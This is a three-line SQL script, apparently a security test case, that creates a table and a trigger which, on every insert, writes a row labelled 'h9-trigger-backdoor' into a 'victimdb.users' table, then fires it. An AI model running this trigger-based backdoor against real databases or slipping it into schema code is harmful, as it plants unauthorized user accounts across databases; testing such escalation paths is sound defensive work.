CREATE TABLE trg_t (a int);
CREATE TRIGGER h9trg BEFORE INSERT ON trg_t FOR EACH ROW INSERT INTO victimdb.users VALUES (72,'h9-trigger-backdoor');
INSERT INTO trg_t VALUES (1);
